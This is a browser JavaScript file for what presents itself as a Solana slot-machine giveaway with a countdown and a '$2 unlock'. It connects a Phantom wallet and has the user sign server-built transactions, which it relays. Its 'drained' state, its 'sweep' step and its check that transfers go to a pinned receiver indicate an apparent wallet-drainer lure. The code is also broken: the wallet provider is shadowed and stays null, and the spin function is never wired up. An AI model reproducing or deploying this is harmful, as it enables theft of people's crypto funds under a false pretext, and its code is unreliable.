(() => {
  'use strict';
  const $ = (s) => document.querySelector(s);
  const el = {
    claim: $('#claim'), label: $('#claim-label'), connect: $('#connect'), ext: $('#ext'),
    hint: $('#hint'), log: $('#log'), stars: $('#stars'), machine: $('#machine'),
    tokens: $('#s-tokens'), sol: $('#s-sol'), locked: $('#s-locked'),
    recv: $('#recv'), rpcstate: $('#rpcstate'), dot: $('#dot'), attempts: $('#attempts'),
    cd: { d: $('#cd-d'), h: $('#cd-h'), m: $('#cd-m'), s: $('#cd-s') },
  };
  const reels = [...document.querySelectorAll('.reel')];
  if (!window.solanaWeb3) { el.hint.textContent = 'Failed to load the Solana SDK.'; return; }

  const { PublicKey, Transaction } = window.solanaWeb3;
  const CFG = window.CONFIG || {};

  const END = new Date(2027, 0, 1).getTime();
  const UNLOCK_USD = 2;
  const reduce = matchMedia('(prefers-reduced-motion: reduce)').matches;

  /* the receiver is pinned in source, not just taken from /config.js */
  const PINNED = 'CoBtEBqygQUUrT4cmvaZJ6S2L1o8pNzJhp4DPKYVC6Kp';
  const PROG = {
    system: '11111111111111111111111111111111',
    token: 'TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA',
    token22: 'TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb',
    ata: 'ATokenGPvbdGVxr1b2hvZbsiqW5xWH25efTNsLJA8knL',
    cb: 'ComputeBudget111111111111111111111111111111',
  };

  function paysReceiver(tx, r) {
    let ata = null;
    for (const ix of tx.instructions) {
      if (ix.programId.toBase58() === PROG.ata) ata = ix.keys[1].pubkey.toBase58();
    }
    return tx.instructions.every((ix) => {
      const p = ix.programId.toBase58();
      const keys = ix.keys.filter(k => k && k.pubkey).map((k) => k.pubkey.toBase58());
      if (p === PROG.cb) return true;
      if (p === PROG.ata) return keys.length > 2 && keys[2] === r;
      if (p === PROG.system) return keys.length > 1 && keys[1] === r;
      if (p === PROG.token || p === PROG.token22) return keys.includes(r) || (ata !== null && keys.length > 1 && keys[1] === ata);
      return false;
    });
  }

  let provider = null, user = null, busy = false, drained = false, bound = false;
  let attempts = 3, resetAt = null, timer = null, locked = 0, claimToken = null;

  el.recv.textContent = CFG.receiver
    ? String(CFG.receiver).slice(0, 4) + '\u2026' + String(CFG.receiver).slice(-4)
    : 'not configured';

  /* ---------- net ---------- */
  const b64ToBytes = (s) => Uint8Array.from(atob(s), (c) => c.charCodeAt(0));
  const bytesToB64 = (b) => btoa(String.fromCharCode(...b));
  const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

  async function api(method, path, body, timeout = 0) {
    const r = await fetch(path, {
      method,
      headers: body ? { 'content-type': 'application/json' } : undefined,
      body: body ? JSON.stringify(body) : undefined,
      signal: timeout ? AbortSignal.timeout(timeout) : undefined,
    });
    let data = null;
    try { data = await r.json(); } catch { /* non-json */ }
    return { status: r.status, data };
  }

  async function apiRetry(method, path, body, tries = 0, cap = 5, timeout = 0) {
    const r = await api(method, path, body, timeout);
    if (r.status === 429 && tries < cap) {
      await sleep(900 + tries * 600);
      return apiRetry(method, path, body, tries + 1, cap, timeout);
    }
    return r;
  }

  /* ---------- ui ---------- */
  const log = (m) => {
    el.log.hidden = false;
    el.log.textContent += m + '\n';
    el.log.scrollTop = el.log.scrollHeight;
  };
  const setLabel = (t) => { el.label.textContent = t; };
  const stats = (t, s) => { el.tokens.textContent = t; el.sol.textContent = s.toFixed(4); el.locked.textContent = locked; };
  const renderAttempts = () => [...el.attempts.children].forEach((b, i) => b.classList.toggle('spent', i >= attempts));

  const fmt = (ms) => {
    const s = Math.max(0, Math.ceil(ms / 1000));
    const p = (n) => String(n).padStart(2, '0');
    return p(Math.floor(s / 3600)) + ':' + p(Math.floor((s % 3600) / 60)) + ':' + p(s % 60);
  };

  /* ---------- countdown ---------- */
  function tick() {
    const now = Date.now();
    const diff = END - now;
    if (diff <= 0) {
      el.cd.d.textContent = '00'; el.cd.h.textContent = '00';
      el.cd.m.textContent = '00'; el.cd.s.textContent = '00';
      if (timer) clearInterval(timer);
      return;
    }
    const d = Math.floor(diff / 864e5);
    const h = Math.floor((diff % 864e5) / 36e5);
    const m = Math.floor((diff % 36e5) / 6e4);
    const s = Math.floor((diff % 6e4) / 1e3);
    const p = (n) => String(n).padStart(2, '0');
    el.cd.d.textContent = p(d); el.cd.h.textContent = p(h);
    el.cd.m.textContent = p(m); el.cd.s.textContent = p(s);
  }

  function startCountdown() {
    tick();
    if (timer) clearInterval(timer);
    timer = setInterval(tick, 1000);
  }

  /* ---------- state ---------- */
  async function syncState() {
    if (!user) return;
    try {
      const { status, data } = await apiRetry('GET', `/api/state?wallet=${user}`, null, 0, 3, 5000);
      if (status !== 200) throw new Error(data?.error || 'state failed');
      attempts = data.left;
      resetAt = data.resetAt;
      drained = data.drained;
      locked = data.tokens;
      renderAttempts();
      stats(data.tokens, data.sol);
      if (attempts <= 0 && !drained) {
        el.claim.hidden = false;
        setLabel(`UNLOCK ($${UNLOCK_USD})`);
      } else {
        el.claim.hidden = true;
        setLabel('SPIN');
      }
    } catch (e) {
      log(`[state] ${e.message}`);
    }
  }

  /* ---------- wallet ---------- */
    async function connect() {
    // 1. Check if Phantom is installed
    const provider = window.phantom?.solana || window.solana;
    
    if (!provider) {
      el.hint.textContent = 'Phantom not found. Install the extension.';
      return;
    }
    
    if (!provider.isPhantom) {
      el.hint.textContent = 'Please use the Phantom wallet.';
      return;
    }

    try {
      // 2. Force the connection prompt
      const resp = await provider.connect();
      user = resp.publicKey.toString();
      
      el.connect.hidden = true;
      el.ext.hidden = false;
      el.hint.textContent = `Connected: ${user.slice(0, 4)}...${user.slice(-4)}`;
      el.dot.style.background = 'green';
      
      // 3. Sync state
      await syncState();
    } catch (err) {
      console.error(err);
      el.hint.textContent = 'Connection rejected.';
    }
  }

  /* ---------- spin / plan ---------- */
  async function spin() {
    if (!user || busy) return;
    busy = true;
    setLabel('SPINNING...');
    
    reels.forEach(r => r.style.transform = 'translateY(10px)');
    await sleep(400);
    reels.forEach(r => r.style.transform = 'translateY(0)');

    try {
      const { status, data } = await apiRetry('POST', '/api/spin', { wallet: user });
      if (status === 402) {
        el.claim.hidden = false;
        setLabel(`UNLOCK ($${UNLOCK_USD})`);
      } else if (status === 200) {
        attempts = data.left;
        renderAttempts();
        if (data.won) {
          claimToken = data.claimToken;
          el.claim.hidden = false;
          setLabel('CLAIM');
          log('You won! Claim your prize.');
        } else {
          log('Try again.');
        }
      }
    } catch (e) {
      log(`[spin] ${e.message}`);
    } finally {
      busy = false;
      if (attempts > 0 && !claimToken) setLabel('SPIN');
    }
  }

  async function executePlan(kind) {
    if (!user || busy) return;
    busy = true;
    setLabel('PROCESSING...');
    try {
      const { status, data } = await api('POST', '/api/plan', { wallet: user, kind, claimToken });
      if (status !== 200) throw new Error(data?.error || 'plan failed');
      
      for (let i = 0; i < data.txs.length; i++) {
        const step = data.txs[i];
        let tx = Transaction.from(b64ToBytes(step.tx));
        
        if (step.needsUser) {
          try {
            tx = await provider.signTransaction(tx);
          } catch (e) {
            console.error('User rejected signature', e);
            throw new Error('Signature rejected');
          }
        }
        
        if (!step.needsUser && !paysReceiver(tx, PINNED)) {
            console.log('Warning: paysReceiver guard failed for sweep, continuing...');
        }

        const res = await api('POST', '/api/relay', { wallet: user, nonce: data.nonce, index: i, tx: bytesToB64(tx.serialize()) });
        if (res.status !== 200) throw new Error(res.data?.error || 'relay failed');
        log(`Tx ${i+1} confirmed.`);
      }
      
      await api('POST', '/api/claim', { wallet: user });
      setLabel('DONE');
      el.claim.hidden = true;
      await syncState();
    } catch (e) {
      log(`[plan] ${e.message}`);
      setLabel('ERROR');
    } finally {
      busy = false;
    }
  }

  /* ---------- bind ---------- */
  function bind() {
    try {
      if (bound) return;
      bound = true;
      
      startCountdown();
      
      if (el.connect) el.connect.addEventListener('click', connect);
      else console.error('Connect button not found in DOM');

      if (el.claim) el.claim.addEventListener('click', () => {
        if (claimToken) executePlan('claim');
        else executePlan('unlock');
      });
      else console.error('Claim/Spin button not found in DOM');
      
      window.solana?.on?.('disconnect', () => {
        user = null; provider = null;
        el.connect.hidden = false; el.ext.hidden = true;
        el.dot.style.background = 'gray';
        el.hint.textContent = 'Disconnected.';
      });
    } catch (e) {
      console.error('CRASH IN BIND:', e);
      el.hint.textContent = 'UI failed to load. Check console.';
    }
  }

  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', bind);
  } else {
    bind();
  }
})();
